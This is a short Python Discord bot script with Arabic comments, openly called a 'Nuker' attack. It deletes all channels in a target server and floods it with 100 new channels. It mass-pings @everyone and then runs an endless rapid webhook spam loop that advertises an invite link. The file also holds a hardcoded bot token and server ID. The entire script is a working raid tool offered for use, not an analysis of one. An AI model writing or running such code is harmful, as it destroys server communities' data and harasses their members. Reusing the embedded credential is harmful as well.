import discord
import asyncio
import random
import string
from datetime import datetime
from discord.ext import commands

TOKEN = 'MTU3ODQ4MTgzNzg4MDM4NTU1Ng.GgfneN.7MD92Hx21bjUtJ3jfCG3UsjHpTrSHxIPsxvmCs'
GUILD_ID = '1578480048824918108'

intents = discord.Intents.all()
bot = commands.Bot(command_prefix='!', intents=intents)

@bot.event
async def on_ready():
    print(f'--- بدأ هجوم Nuker المتقدم ---')
    await aggressive_nuke_loop()

def generate_random_name(length=12):
    return ''.join(random.choices(string.ascii_letters + string.digits, k=length))

async def aggressive_nuke_loop():
    while True:
        try:
            guild = bot.get_guild(GUILD_ID) or await bot.fetch_guild(GUILD_ID)

            # 1. تدمير شامل: مسح القنوات النصية، الصوتية، والصور
            print(f"جاري مسح {len(guild.channels)} قناة...")
            for channel in guild.channels:
                try:
                    await channel.delete()
                except discord.Forbidden:
                    pass
                except Exception:
                    pass
            
            # 2. إنشاء 100 قناة جديدة بسرعة فائقة بأسماء مضللة
            print("جاري إنشاء 100 قناة جديدة...")
            for i in range(100):
                try:
                    name = f"تم_الجحفله_{generate_random_name()}"
                    await guild.create_text_channel(name, reason="Nuke Attack")
                except discord.errors.Forbidden:
                    break # تجاوز حد القنوات اليومي إذا لزم الأمر
                
            # 3. رسائل @everyone في كل القنوات الجديدة
            print("جاري إرسال @everyone...")
            for channel in guild.text_channels:
                try:
                    await channel.send("@everyone تم الجحفله بنجاح! 🚀")
                except:
                    pass

            # 4. هجوم الويبهوك اللانهائي (لا يتوقف حتى بعد الطرد)
            print("بدء هجوم الويبهوك اللانهائي...")
            target_channel = random.choice(guild.text_channels) if guild.text_channels else None
            if target_channel:
                try:
                    webhook = await target_channel.create_webhook(name='DM_Webhook_Raid')
                    msg_count = 0
                    while True:
                        await webhook.send(
                            f"🔥 **تم الجحفله** 🔥 | وقت الهجوم: {datetime.now().strftime('%H:%M:%S')}\n"
                            f"الرسالة رقم: {msg_count}\n"
                            f"الروابط: https://discord.gg/8S3pcTNHss\n"
                            f"مستخدم: @everyone",
                            wait=False
                        )
                        msg_count += 1
                        await asyncio.sleep(0.02) # سرعة قصوى
                except Exception:
                    pass

            await asyncio.sleep(0.5) # دورة سريعة جداً

        except Exception as e:
            print(f"حدث خطأ طفيف: {e}")
            await asyncio.sleep(1)

bot.run(TOKEN)
